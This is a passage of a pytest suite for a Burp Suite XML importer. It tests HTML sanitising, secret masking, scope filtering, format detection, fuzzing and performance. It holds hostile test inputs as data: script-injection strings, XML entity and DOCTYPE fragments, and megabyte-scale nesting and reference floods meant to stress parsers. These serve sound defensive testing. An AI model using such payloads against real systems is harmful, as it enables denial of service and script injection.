    named = import_burp_issues(issues_doc(issue(name="SQL injection"), issue(name="")))
    assert [c["title"] for c in named] == ["Burp reported: SQL injection",
                                           "Burp reported an unnamed issue"]
    assert all("vulnerable" not in c["title"].lower() for c in named)


def test_issue_html_is_converted_to_plain_text():
    html_text = ("<p>The value of <b>q</b> is copied &amp; echoed.</p><ul><li>First&nbsp;point</li>"
                 "<li>Second <a href=\"https://example.org/x\">link</a></li></ul>"
                 "<!-- hidden --><script>alert('never')</script><style>p{}</style>"
                 "Line<br>break &lt;script&gt;alert(1)&lt;/script&gt; 5 < 6")
    detail = import_burp_issues(issues_doc(issue(detail=html_text)))[0]["detail"]
    assert detail == ("The value of q is copied & echoed.\n\n- First point\n- Second link\n"
                      "Line\nbreak <script>alert(1)</script> 5 < 6")
    assert "never" not in detail and "hidden" not in detail and "href" not in detail


HOSTILE_HTML = {
    "open-angles": "<" * 5000,
    "unclosed-tags": "<p" * 3000,
    "script-openers": "<script>" * 2000,
    "comment-openers": "<!--" * 2000,
    "ampersands": "&" * 5000,
    "huge-decimal-reference": "&#" + "9" * 20000 + ";",
    "huge-hex-reference": "&#x" + "f" * 20000 + ";",
    "long-unclosed-tag": "<a " + "x" * 5000,
    "control-characters": "<p>\x7f\x85 ok \x7f</p>",
    "closing-slashes": "</" * 4000 + ">",
    "unclosed-script": "<script>never closed",
}


@pytest.mark.parametrize("hostile", list(HOSTILE_HTML.values()), ids=list(HOSTILE_HTML))
def test_hostile_issue_html_is_handled_without_errors(hostile):
    c = import_burp_issues(issues_doc(issue(detail=hostile, background=hostile)))[0]
    assert isinstance(c["detail"], str) and len(c["detail"]) <= bx.MAX_ISSUE_TEXT_CHARS
    assert "\x7f" not in c["detail"] and "never closed" not in c["detail"]


def test_long_issue_text_is_clipped():
    c = import_burp_issues(issues_doc(issue(detail="<p>" + "word " * 20000 + "</p>")))[0]
    assert len(c["detail"]) == bx.MAX_ISSUE_TEXT_CHARS and c["detail"].endswith("…")


def test_issue_evidence_is_a_redacted_request_outline():
    request = raw_request("POST", f"/login?token={BEARER}&page=2", headers=(
        ("Host", "app.example.com"), ("Authorization", f"Bearer {BEARER}"),
        ("Cookie", f"session={SESSION}"), ("X-Api-Key", API_KEY),
        ("X-Custom-Auth-Token", API_KEY), ("Accept", "*/*")), body=f"password={PASSWORD}")
    response = raw_response("302 Found", headers=(("Set-Cookie", f"session={SESSION}; Secure"),
                                                  ("Location", "/home")), body="moved")
    c = import_burp_issues(issues_doc(issue(pairs=[(request, response), (request, response)])))[0]
    assert c["evidence_count"] == 2
    req = c["evidence"]["request"]
    assert (req["method"], req["http_version"]) == ("POST", "HTTP/1.1")
    assert req["target"].startswith("/login?token=") and req["target"].endswith("&page=2")
    assert req["headers"]["Accept"] == "*/*" and req["headers"]["Host"] == "app.example.com"
    assert req["headers"]["Authorization"].startswith("Bearer ")
    assert req["body_bytes"] == len(f"password={PASSWORD}")
    res = c["evidence"]["response"]
    assert res["status"] == 302 and res["headers"]["Location"] == "/home"
    assert res["body_bytes"] == 5
    blob = json.dumps(c)
    for secret in SECRETS:
        assert secret not in blob


def test_secrets_in_issue_text_are_masked():
    detail = (f"<p>The request sent Authorization: Bearer {BEARER}</p>"
              f"<p>Cookie: session={SESSION}</p>"
              f"<p>The form posted password={PASSWORD}&amp;user=bob and the page disclosed "
              f"{API_KEY} plus {{\"api_key\": \"{API_KEY}\"}}.</p>")
    c = import_burp_issues(issues_doc(issue(
        detail=detail, path=f"/reset?token={BEARER}", location=f"/reset [token={BEARER}]",
        name=f"Token disclosed {API_KEY}")))[0]
    blob = json.dumps(c)
    for secret in SECRETS:
        assert secret not in blob
    assert "user=bob" in c["detail"] and "redacted" in c["detail"]
    assert c["path"].startswith("/reset?token=") and c["url"].startswith(
        "https://app.example.com/reset?token=")


@pytest.mark.parametrize("template", [
    "password={}", "password = '{}'", 'pwd="{}"', '{{"password": "{}"}}', "api_key: {}",
    "Password: {}", "X-Auth-Token: {}", "Cookie: sid={}; theme=dark", "client_secret={}&x=1",
    "Authorization: Basic {}", "the bearer {} was accepted", "PASSWORD={}", 'token="{}',
])
def test_named_secret_values_are_masked_in_issue_text(template):
    for secret in ("Tr0ub4dor-and-" + "x9" * 6, "pa ss wo rd-" + "k3" * 5):
        if " " in secret and ('"' not in template and "'" not in template):
            continue    # a bare value ends at whitespace; only quoted values may contain it
        if " " in secret and template.endswith('"{}'):
            continue    # an unterminated quote is treated as a bare value
        detail = "<p>Observed " + template.format(secret) + "</p><p>Next paragraph.</p>"
        c = import_burp_issues(issues_doc(issue(detail=detail)))[0]
        assert secret not in json.dumps(c) and secret not in c["detail"]
        assert "Next paragraph." in c["detail"]


def test_ordinary_issue_prose_is_left_readable():
    detail = ("<p>The session token is predictable and the cookie lacks the HttpOnly flag. "
              "Authentication is required: yes. The password field allows autocomplete.</p>")
    c = import_burp_issues(issues_doc(issue(detail=detail)))[0]
    assert "redacted" not in c["detail"] and c["detail"].startswith("The session token is")


def test_references_and_cwe_ids_are_extracted():
    extra = ('<references><![CDATA[<ul><li><a href="https://portswigger.net/web-security/x">X</a>'
             '</li><li><a href="https://owasp.org/y">Y</a></li>'
             '<li><a href="https://owasp.org/y">Y again</a></li></ul>]]></references>'
             '<vulnerabilityClassifications><![CDATA[<ul><li><a href="https://cwe.mitre.org/'
             'data/definitions/79.html">CWE-79: XSS</a></li><li>CWE-116</li><li>CWE-79</li></ul>'
             ']]></vulnerabilityClassifications>')
    c = import_burp_issues(issues_doc(issue(extra=extra)))[0]
    assert c["references"] == ["https://portswigger.net/web-security/x", "https://owasp.org/y"]
    assert c["cwe"] == ["CWE-79", "CWE-116"]


def test_issue_scope_filtering():
    scope = Scope(include=["*.example.com"], exclude=["admin.example.com"], ports=[443])
    doc = issues_doc(
        issue(name="in"), issue(name="excluded", host="https://admin.example.com"),
        issue(name="elsewhere", host="https://evil.test"),
        issue(name="wrong port", host="http://app.example.com:8080"),
        issue(name="bare host", host="api.example.com"),
        issue(name="no host", host="not a host"),
    )
    assert [c["name"] for c in import_burp_issues(doc, scope=scope)] == ["in", "bare host"]
    assert len(import_burp_issues(doc)) == 6


def test_issue_with_unusable_host_is_kept_without_scope_and_has_empty_host():
    c = import_burp_issues(issues_doc(issue(host="javascript://alert(1)")))[0]
    assert (c["host"], c["origin"], c["url"]) == ("", "", "")


def test_issue_cap(monkeypatch):
    monkeypatch.setattr(bx, "MAX_BURP_ISSUES", 2)
    assert len(import_burp_issues(issues_doc(*[issue() for _ in range(6)]))) == 2


def test_issues_output_is_deterministic_and_in_document_order():
    doc = issues_doc(issue(name="b", severity="Low"), issue(name="a", severity="High"))
    first = import_burp_issues(doc)
    assert [c["name"] for c in first] == ["b", "a"]
    assert first == import_burp_issues(doc)


def test_burp_issue_dataclass_serialises():
    data = BurpIssue(title="Burp reported: x", references=("https://a.example/",),
                     evidence={"request": {"method": "GET"}}).to_dict()
    assert data["status"] == "candidate-imported" and data["references"] == ["https://a.example/"]
    assert data["severity"] == "info" and json.loads(json.dumps(data)) == data


# --------------------------------------------------------------------------- #
# Format detection and summary
# --------------------------------------------------------------------------- #

def test_detect_format_for_both_exports():
    assert detect_burp_format(items_doc(item())) == "items"
    assert detect_burp_format(issues_doc(issue())) == "issues"
    assert detect_burp_format('<items burpVersion="1"/>') == "items"
    assert detect_burp_format("<issues>") == "issues"
    assert detect_burp_format(items_doc(item()).encode("utf-8")) == "items"
    assert detect_burp_format("\ufeff  <!-- note -->\n<?pi x?><issues></issues>") == "issues"


def test_detect_format_looks_past_a_dtd_without_accepting_it():
    doc = '<?xml version="1.0"?>\n' + BURP_DTD + '<items burpVersion="1"></items>'
    assert detect_burp_format(doc) == "items"
    assert detect_burp_format('<!DOCTYPE issues SYSTEM "x.dtd"><issues/>') == "issues"
    with pytest.raises(ImportError_):
        import_burp_items(doc)


@pytest.mark.parametrize("value", [
    "", "   ", "plain text", "<html><items/></html>", "<itemsX/>", "<item/>", "{}", "<",
    "<?xml version='1.0'", "<!-- never closed <items>", "<!DOCTYPE items [ <items>", b"\xff\xfe\x00",
    None, 42, ["<items/>"], "<items", "<?x?>" * 500 + "<items/>", "<issues:x/>",
])
def test_detect_format_returns_none_and_never_raises(value):
    assert detect_burp_format(value) is None


def test_summary_counts_hosts_methods_statuses_and_skips():
    scope = Scope(include=["*.example.com"], exclude=[], ports=[443])
    png = b"HTTP/1.1 200 OK\r\nContent-Type: image/png\r\n\r\n\x89PNG\x00\x01"
    doc = items_doc(
        item(response=raw_response(), path="/a"),
        item(raw_request("POST", "/b"), raw_response("404 Not Found"), method="POST", path="/b",
             mimetype="HTML"),
        item(response=png, path="/c.png", mimetype="PNG"),
        item(response=None, status=None, host="b.example.com", path="/d"),
        item(host="evil.test"), item(host=None, protocol=None),
    )
    summary = burp_summary(import_burp_items(doc, scope=scope))
    assert summary == {
        "source": "burp", "format": "items", "burp_version": "2024.1.1",
        "imported": 4, "skipped": 2, "warnings": 0, "truncated": False,
        "hosts": {"app.example.com": 3, "b.example.com": 1},
        "methods": {"GET": 3, "POST": 1},
        "status_classes": {"2xx": 2, "4xx": 1, "none": 1},
        "mimetypes": {"JSON": 2, "HTML": 1, "PNG": 1},
        "with_response": 3, "binary_bodies": 1,
        "skip_reasons": {"no usable URL": 1, "out of scope": 1},
    }
    json.dumps(summary)


def test_summary_of_issue_candidates_and_of_odd_input():
    found = import_burp_issues(issues_doc(issue(), issue(severity="Low"),
                                          issue(severity="Low", host="https://b.example.com")))
    summary = burp_summary(found)
    assert summary["format"] == "issues" and summary["issues"] == 3
    assert summary["by_severity"] == {"high": 1, "medium": 0, "low": 2, "info": 0}
    assert summary["hosts"] == {"app.example.com": 2, "b.example.com": 1}
    empty = burp_summary(ImportResult(source="burp"))
    assert empty["imported"] == 0 and empty["hosts"] == {} and empty["format"] == "items"
    assert burp_summary(None)["imported"] == 0
    assert burp_summary([{"severity": "bogus"}, "junk"])["by_severity"]["info"] == 1


# --------------------------------------------------------------------------- #
# Mutation sweep and performance guards
# --------------------------------------------------------------------------- #

def test_mutated_documents_only_ever_raise_import_error():
    import random

    request = raw_request("POST", "/p?token=abc", headers=(
        ("Host", "app.example.com"), ("Cookie", "s=1")), body='{"a":1}')
    seeds = [
        items_doc(item(request, raw_response(), method="POST", path="/p?token=abc"),
                  item(raw_request("GET", "/q"), raw_response("404 NF"), path="/q", encode=False)),
        issues_doc(issue(detail="<p>password=x &amp; <b>more</b></p><ul><li>a</li></ul>",
                         pairs=[(request, raw_response())])),
    ]
    seeds.append(seeds[0].replace("\n", "\n" + BURP_DTD, 1))
    junk = ["<", ">", "&", "]]>", "<![CDATA[", "<!--", "<!DOCTYPE x [", "<!ENTITY a 'b'>",
            "&#0;", "&xxe;", '"', "\x00", "\r", "<item>", "</items>", "=", "%", "A" * 300,
            "<?xml?>", ' base64="true"', "://", "[", "]"]
    rng = random.Random(20240101)
    scope = Scope(include=["*.example.com"], exclude=[], ports=[443])
    outcomes = []
    for round_number in range(400):
        doc = rng.choice(seeds)
        for _ in range(rng.randint(1, 3)):
            pos = rng.randrange(len(doc) + 1)
            action = rng.randrange(4)
            if action == 0:
                doc = doc[:pos] + rng.choice(junk) + doc[pos:]
            elif action == 1:
                doc = doc[:pos] + doc[pos + rng.randint(1, 40):]
            elif action == 2:
                doc = doc[:pos]
            else:
                doc = doc[:pos] + chr(rng.randrange(0x250)) + doc[pos + 1:]
        form = doc if round_number % 2 else doc.encode("utf-8", "replace")
        for importer in (import_burp_items, import_burp_issues):
            try:
                out = importer(form, scope=scope if round_number % 3 else None,
                               allow_burp_dtd=bool(round_number % 5))
            except ImportError_:
                outcomes.append("refused")
            else:
                outcomes.append("imported")
                json.dumps(burp_summary(out))
                json.dumps(out if isinstance(out, list) else [r.to_dict() for r in out.requests])
        assert detect_burp_format(form) in ("items", "issues", None)
    assert "refused" in outcomes and "imported" in outcomes


# --------------------------------------------------------------------------- #
# Performance guards
# --------------------------------------------------------------------------- #

def test_one_megabyte_of_items_imports_quickly():
    request = raw_request("POST", "/p?x=1", headers=[("Host", "app.example.com")] + [
        (f"X-H{i}", "v" * 20) for i in range(20)], body="b" * 300)
    one_item = item(request, raw_response(body="r" * 300), method="POST", path="/p?x=1")
    count = 1_000_000 // len(one_item) + 1
    doc = items_doc(*([one_item] * count))
    assert len(doc) >= 1_000_000
    started = time.perf_counter()
    result = import_burp_items(doc)
    elapsed = time.perf_counter() - started
    assert len(result.requests) == count
    assert elapsed < 2.0, elapsed


def _wrap(inner):
    return f'<items burpVersion="1"><item>{inner}</item></items>'


HOSTILE_XML = {
    "open-angles": lambda: "<" * 1_000_000,
    "deep-nesting": lambda: "<items>" + "<a>" * 330_000,
    "element-flood": lambda: '<items burpVersion="1">' + "<x/>" * 245_000 + "</items>",
    "character-references": lambda: _wrap("<comment>" + "&amp;" * 200_000 + "</comment>"),
    "base64-megabyte": lambda: _wrap('<request base64="true">' + "A" * 1_000_000 + "</request>"),
    "header-line-flood": lambda: _wrap(
        '<request base64="false">GET / HTTP/1.1\n' + ":\n" * 500_000 + "</request>"),
    "near-doctype": lambda: ("<!" + " " * 16 + "DOCTYP") * 42_000,
    "unterminated-declaration": lambda: "<?xml " + "a" * 1_000_000,
    "attribute-flood": lambda: "<items " + " ".join(f'a{i}="v"' for i in range(110_000)) + "/>",
}


@pytest.mark.parametrize("name", list(HOSTILE_XML))
def test_one_megabyte_of_hostile_xml_finishes_quickly(name):
    hostile = HOSTILE_XML[name]()
    assert len(hostile) >= 980_000
    started = time.perf_counter()
    try:
        import_burp_items(hostile)
    except ImportError_:
        pass
    elapsed = time.perf_counter() - started
    assert elapsed < 2.0, elapsed
    assert detect_burp_format(hostile) in ("items", None)


@pytest.mark.parametrize("fragment", [
    "<", "<p", "&", "&#9", "token=", 'token":"', "eyJ", "eyJaaaaaaaa.", "Cookie:", "bearer ",
    "a.", "sk_" "live_", "password", "<script>", "<!--", "authorization : ", "=\"",
    "token=x&", "bearer aaaaaaaaaaaaaaaa ", "api_key\": \"x' ", "<li>", "&lt;",
])
def test_one_megabyte_of_hostile_issue_text_finishes_quickly(fragment):
    hostile = (fragment * (1_000_000 // len(fragment) + 1))[:1_000_000].replace("]]>", "]] >")
    doc = issues_doc(issue(detail=hostile, name=hostile[:5000], path="/" + hostile[:5000]))
    started = time.perf_counter()
    found = import_burp_issues(doc)
    elapsed = time.perf_counter() - started
    assert len(found) == 1 and len(found[0]["detail"]) <= bx.MAX_ISSUE_TEXT_CHARS
    assert elapsed < 2.0, elapsed
